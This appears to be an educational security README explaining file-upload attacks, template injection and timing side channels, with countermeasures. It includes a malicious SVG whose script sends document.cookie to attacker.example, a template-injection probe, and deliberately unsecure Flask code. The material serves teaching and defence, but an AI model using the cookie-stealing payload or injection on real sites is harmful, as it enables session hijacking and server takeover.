# File Attacks and Side Channel Attacks

## File Attacks

A **file attack** is when a threat actor hides malicious code _inside a file_ and tricks a victim into opening or uploading it. The file looks normal (a spreadsheet, a picture, a PDF), but when it is opened, downloaded, or displayed by a website, the hidden code runs.

There are two main ways file attacks happen:

1. **The user opens a booby-trapped file** (for example, a spreadsheet that runs a macro).
2. **A website lets users upload files** and then serves those files back to other people without checking them properly.

### Example 1: A malicious file sent in an email

See [index.html](index.html), which is set up as an example file attack approach that is sent in a convincing email that disarms the victim's response to any script/macro warnings from Excel. The [urgent_finance_review.xlsm](urgent_finance_review.xlsm) example spreadsheet only has a simple prompt box. However, it is only a few more lines of code to silently install key-logging software that reports back to the threat actor. In Excel you can view the script by enabling the 'Developer' ribbon and selecting 'Visual Basic'. School computers have security settings that disable VB scripts in Excel, so you may want to test it on your personal laptop to see it working.

### Example 2: A malicious SVG uploaded to a website

This is the type of file attack most relevant to a web app like The Unsecure PWA. Imagine a website that lets users upload a profile picture. Pictures feel safe, so developers often forget to check them carefully.

An **SVG** is an image format, but unlike a `.png` or `.jpg`, an SVG is actually a **text file written in XML** — and the browser is allowed to run `<script>` tags inside it. That means an attacker can create an "image" that is really a tiny program.

Here is a malicious SVG. It looks like an image file (`profile.svg`), but it contains JavaScript:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <rect width="200" height="200" fill="lightblue" />
  <text x="20" y="100">Just a harmless picture :)</text>
  <script>
    // This runs in the victim's browser when the SVG is opened directly.
    // A real attacker would steal the victim's login cookie like this:
    fetch("https://attacker.example/steal?c=" + document.cookie);
  </script>
</svg>
```

**What goes wrong, step by step:**

1. The attacker uploads `profile.svg` as their profile picture.
2. The website saves the file and later shows it to other users.
3. When a victim's browser opens that SVG, the hidden `<script>` runs.
4. The script grabs the victim's session cookie and sends it to the attacker, who can now log in as the victim.

> [!NOTE]
> This is closely related to [Cross Site Scripting - XSS](../XSS/README.md). The SVG is just the _delivery method_ — the real damage is the script running in someone else's browser.

### Why "just checking the file extension" is not enough

A common beginner mistake is to "validate" an upload by only looking at the file name:

```python
# WEAK CHECK - do not rely on this alone!
if filename.endswith(".svg") or filename.endswith(".png"):
    save_file(uploaded_file)  # an SVG with a <script> still gets through
```

This does **not** stop the attack, because a malicious SVG genuinely _is_ an `.svg` file. An attacker can also rename files to sneak past simple checks. You need to check **what the file really is and what it contains**, not just its name.

## How to countermeasure file attacks

- **Validate uploads properly** (not just the file extension):
  - Check the real file type (the "magic bytes" / content), not only the name.
  - Keep an **allow-list** of safe types you actually need (e.g. `.png`, `.jpg`) and reject everything else.
  - Set a maximum file size.
- **Never trust an uploaded file's name.** Rename files to a safe, random name when you save them.
- **Store and serve uploads safely:**
  - Save uploads _outside_ the web root, or serve them from a separate domain.
  - Send images with `Content-Type: image/png` and `Content-Disposition: attachment` so the browser downloads them instead of running them.
  - For SVGs specifically, _sanitise_ them to strip out `<script>` tags, or convert them to a safe format like PNG.
- **Use a [Content Security Policy - CSP](../content_security_policy/README.md)** to stop injected scripts from running.
- Countermeasure related vulnerabilities:
  - [Cross Frame Scripting - XFS](../XFS/README.md)
  - [Cross Site Request Forgery - CSRF](../CSRF/README.md)
  - [Cross Site Scripting - XSS](../XSS/README.md)
  - [Broken Authentication and Session Management](../broken_authentication_and_session_management/README.md).
- Implement [Two Factor Authentication - 2FA](../two_factor_authentication/README.md).
- End-user education
- Allow-list firewalls
- Application control policies

## Unsecure and secure patterns

The unsecure code is copied directly from The Unsecure PWA. The secure code is one way to patch it.

### Pattern 1: User input written into a template file

<table>
<tr>
<th align="left">❌ Unsecure</th>
<td>

[user_management.py](../../user_management.py), `listFeedback()`

```python
def listFeedback():
    con = sql.connect("database_files/database.db")
    cur = con.cursor()
    data = cur.execute("SELECT * FROM feedback").fetchall()
    con.close()
    f = open("templates/partials/success_feedback.html", "w")
    for row in data:
        f.write("<p>\n")
        f.write(f"{row[1]}\n")
        f.write("</p>\n")
    f.close()
```

</td>
</tr>
<tr>
<th align="left">✅ Secure</th>
<td>

[user_management.py](../../user_management.py)

```python
def listFeedback():
    con = sql.connect("database_files/database.db")
    cur = con.cursor()
    data = cur.execute("SELECT feedback FROM feedback").fetchall()
    con.close()
    return data
```

[main.py](../../main.py), each time `success.html` is rendered

```python
return render_template(
    "/success.html",
    state=True,
    value="Back",
    feedback=dbHandler.listFeedback(),
)
```

[templates/success.html](../../templates/success.html), replacing the `include` line

```html
{% for row in feedback %}
<p>{{ row[0] }}</p>
{% endfor %}
```

</td>
</tr>
<tr>
<th align="left">💡 Why it is better</th>
<td>

The unsecure app saves feedback into a file in the `templates` folder, and Flask then runs that file as a template. Try the feedback `{{ 7*7 }}` and the page displays `49`, which proves the server ran the user's input as code. From there, a threat actor could read files or take over the server. In the secure version, no user input is ever written to a file that the server runs. It stays in the database and is displayed as plain text.

</td>
</tr>
</table>

## Side Channel Attacks

A side-channel attack does not target a program or its code directly. Rather, a side-channel attack attempts to gather information or influence the program execution of a system by measuring or exploiting indirect effects of the system or its hardware. Put simply, a side channel attack breaks cryptography by exploiting information inadvertently leaked by a system when performing cryptography. This can be achieved by measuring or analysing various physical parameters such as supply current, execution time, and electromagnetic emission and then using machine learning to reverse engineer the cryptography.

[Time based information leak](side_channel_example/README.md) is an example side channel attack which exploits the comparison of response times for correct and incorrect usernames that would then inform a brute force attack.

### A simple way to think about it

> You knock on a door. If nobody lives there, you get silence straight away. If somebody does, you hear footsteps first. Nobody told you the house was occupied, but the delay did.

The Unsecure PWA has the same problem. It replies straight away if a username does not exist, but takes longer if it does. The delay tells the threat actor which usernames are real.

## How to countermeasure side channel attacks

Side-channel attacks can be tricky to defend against. They are difficult to detect in action, often do not leave any trace and may not alter a system while it's running.

- Understand how the attack can be executed in the specific context of the application and user, then [code review](../security_testing_approaches/README.md#code-review) with specific scenarios in mind.
- Make the software take the same amount of time whatever the secret values are.
- Do the same work for valid and invalid input. For example, check a password hash even when the username does not exist.
- Do not rely on random delays. One roll of a die tells you little, but the average of 100 rolls is predictable. In the same way, an attacker can average the times of many logins to cancel out the randomness.
- Implement tighter rate limiting on login pages. For example, install and configure [Flask Limiter](https://flask-limiter.readthedocs.io/en/stable/)

The example below makes every login take the same time by waiting until a fixed time has passed. Choose a time that is longer than your slowest login, because a login that takes longer would still leak information. See the [side channel example](side_channel_example/README.md) for how to make the login do equal work as well.

```python
import time
import user_management as dbHandler


def authenticate_user(username, password):
    start = time.time()
    is_logged_in = dbHandler.retrieveUsers(username, password)
    time_taken = time.time() - start

    # Wait so that every login takes half a second
    if time_taken < 0.5:
        time.sleep(0.5 - time_taken)
    return is_logged_in
```
